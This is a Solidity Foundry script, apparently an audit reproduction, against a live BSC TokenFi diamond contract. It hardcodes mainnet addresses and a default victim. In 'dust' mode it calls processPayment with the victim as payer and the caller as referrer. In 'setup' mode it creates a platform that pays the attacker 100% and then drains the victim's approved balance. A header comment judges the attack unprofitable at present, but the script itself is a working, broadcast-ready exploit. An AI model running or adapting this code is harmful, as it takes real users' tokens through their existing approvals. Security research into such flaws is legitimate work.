// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function envAddress(string calldata) external view returns (address);
    function envOr(string calldata, uint256) external view returns (uint256);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envOr(string calldata, address) external view returns (address);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface ITokenFiDiamond {
    struct TokenInfo721 {
        string name; string symbol; string collectionLogo; string baseURI;
        uint256 maxSupply; bool isPublicMintEnabled; bool isAdminMintEnabled; address owner;
    }
    struct PublicErc721MintPaymentInfo {
        uint256 usdPrice; address treasury; uint256 burnBasisPoints; uint256 referrerBasisPoints;
    }
    struct CreateErc721Input {
        TokenInfo721 tokenInfo; PublicErc721MintPaymentInfo publicMintPaymentInfo;
        address referrer; address paymentToken;
    }
    struct ProcessPaymentInput {
        bytes32 platformId; uint32[] services; uint32[] serviceAmounts;
        address referrer; address user; address tokenAddress;
    }
    function createErc721(CreateErc721Input calldata) external payable returns (address);
    function processPayment(ProcessPaymentInput calldata) external payable returns (uint256);
    function getPaymentId() external view returns (uint256);
}

/*
 * TokenFi BSC audit/reproduction runner. The finding is NO-GO at live state:
 *  - existing LaunchPad Project platform pays only 20% referrer share;
 *  - current min(balance,allowance) over 27 approved historical payers is 0.030034 USDT
 *    + 6.387463398 TOKEN (~0.00654 USDT), so gross referrer share <= ~0.0073 USDT;
 *  - one processPayment transaction estimated ~446,821 gas (~0.0102 USD at 0.05 gwei),
 *    so current extraction is net negative;
 *  - the 100% referrer route needs a $50 platform creation fee and a funded victim.
 *
 * MODE=dust  : existing platform (0.001 USDT service, 20% referrer), no setup
 * MODE=setup : create attacker platform (refBP=10000, treasury=owner) for $50 then drain
 */
contract Run {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant DIAMOND = 0xb8d8701589cE9cecbCEdc8DbDAdff30E987Ee0e8;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant TOKEN = 0x4507cEf57C46789eF8d1a19EA45f4216bae2B528;
    bytes32 constant LAUNCHPAD_PROJECT =
        0x000000000000000000000038c58ebcf6ac8a6c4f35402a96b58635da27d912d5;
    address constant DEFAULT_VICTIM = 0xC29db73d066A65B24Cf90a4e375CD674eC5C476E;

    event PhaseResult(string mode, address caller, uint256 victim, uint256 paymentIdBefore, uint256 paymentIdAfter);

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL empty");
        address caller = vm.addr(pk);
        string memory mode = vm.envOr("MODE", string("dust"));
        address victim = vm.envOr("VICTIM", DEFAULT_VICTIM);
        address payToken = vm.envOr("PAY_TOKEN", USDT);
        uint32 amount = uint32(vm.envOr("SERVICE_AMOUNT", uint256(24)));

        vm.startBroadcast(pk);
        uint256 pid0 = ITokenFiDiamond(DIAMOND).getPaymentId();
        uint256 pid;
        if (keccak256(bytes(mode)) == keccak256(bytes("dust"))) {
            uint32[] memory services = new uint32[](1); services[0] = 0;
            uint32[] memory amounts = new uint32[](1); amounts[0] = amount;
            pid = ITokenFiDiamond(DIAMOND).processPayment(
                ITokenFiDiamond.ProcessPaymentInput({
                    platformId: LAUNCHPAD_PROJECT,
                    services: services,
                    serviceAmounts: amounts,
                    referrer: caller,
                    user: victim,
                    tokenAddress: payToken
                })
            );
        } else if (keccak256(bytes(mode)) == keccak256(bytes("setup"))) {
            uint256 feeWei = vm.envOr("SETUP_FEE_WEI", uint256(0.12 ether));
            uint256 victimBal = IERC20(payToken).balanceOf(victim);
            address newToken = ITokenFiDiamond(DIAMOND).createErc721{value: feeWei}(
                ITokenFiDiamond.CreateErc721Input({
                    tokenInfo: ITokenFiDiamond.TokenInfo721({
                        name: "AuditPlatform", symbol: "AUD", collectionLogo: "", baseURI: "",
                        maxSupply: 1, isPublicMintEnabled: false, isAdminMintEnabled: false,
                        owner: DIAMOND
                    }),
                    publicMintPaymentInfo: ITokenFiDiamond.PublicErc721MintPaymentInfo({
                        usdPrice: victimBal, treasury: caller, burnBasisPoints: 0,
                        referrerBasisPoints: 10000
                    }),
                    referrer: address(0),
                    paymentToken: address(0)
                })
            );
            uint32[] memory services = new uint32[](1); services[0] = 0;
            uint32[] memory amounts = new uint32[](1); amounts[0] = 1;
            pid = ITokenFiDiamond(DIAMOND).processPayment(
                ITokenFiDiamond.ProcessPaymentInput({
                    platformId: bytes32(uint256(uint160(newToken))),
                    services: services,
                    serviceAmounts: amounts,
                    referrer: caller,
                    user: victim,
                    tokenAddress: payToken
                })
            );
        } else {
            revert("MODE must be dust|setup");
        }
        vm.stopBroadcast();
        emit PhaseResult(mode, caller, uint256(uint160(victim)), pid0, pid);
    }
}
